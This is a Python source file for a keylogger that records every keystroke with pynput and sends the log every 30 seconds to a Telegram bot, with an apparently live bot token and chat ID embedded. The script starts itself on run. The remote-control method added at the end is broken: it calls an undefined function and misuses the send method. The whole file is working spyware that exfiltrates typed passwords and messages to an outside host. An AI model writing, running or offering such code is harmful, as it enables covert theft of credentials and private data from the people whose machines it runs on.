import pynput.keyboard
import threading
import requests
import json


class TelegramKeylogger:
    def __init__(self, time_interval, bot_token, chat_id):
        self.log = "Keylogger started\n"
        self.interval = time_interval
        self.bot_token = bot_token
        self.chat_id = chat_id

    def append_to_log(self, string):
        self.log = self.log + string

    def process_key_press(self, key):
        try:
            current_key = str(key.char)
        except AttributeError:
            if key == key.space:
                current_key = " "
            elif key == key.backspace:
                current_key = "<BACKSPACE>"
            elif key == key.enter:
                current_key = "\n"
            else:
                current_key = f" [{str(key)}] "
        self.append_to_log(current_key)

    def send_to_telegram(self):
        url = f"https://api.telegram.org/bot{self.bot_token}/sendMessage"
        payload = {
            'chat_id': self.chat_id,
            'text': self.log,
            'parse_mode': 'HTML'
        }
        try:
            response = requests.post(url, data=payload)
            if response.status_code == 200:
                print("Log sent successfully")
            else:
                print(f"Failed to send log: {response.text}")
        except Exception as e:
            print(f"Error sending to Telegram: {e}")

    def report(self):
        if self.log.strip():  # Only send if there's content
            self.send_to_telegram()
            self.log = ""
        timer = threading.Timer(self.interval, self.report)
        timer.daemon = True
        timer.start()

    def start(self):
        keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
        with keyboard_listener:
            self.report()
            keyboard_listener.join()

    # Add this method to the TelegramKeylogger class
    def handle_commands(self, message):
        if not is_authorized_user(message['from']['id']):
            self.send_to_telegram("Unauthorized access attempt detected")
            return

        if message['text'] == '/start':
            self.send_to_telegram("Keylogger is active")
        elif message['text'] == '/stop':
            self.send_to_telegram("Stopping keylogger")
            # Add code to stop the keylogger

# Replace with your bot token and chat ID
BOT_TOKEN = "8848766895:AAHxrjSBn3-J8Ep6XWwHFGbuHPiWoGZJZxU"
CHAT_ID = "1977344079"

# Create and start the keylogger (sends logs every 30 seconds)
keylogger = TelegramKeylogger(30, BOT_TOKEN, CHAT_ID)
keylogger.start()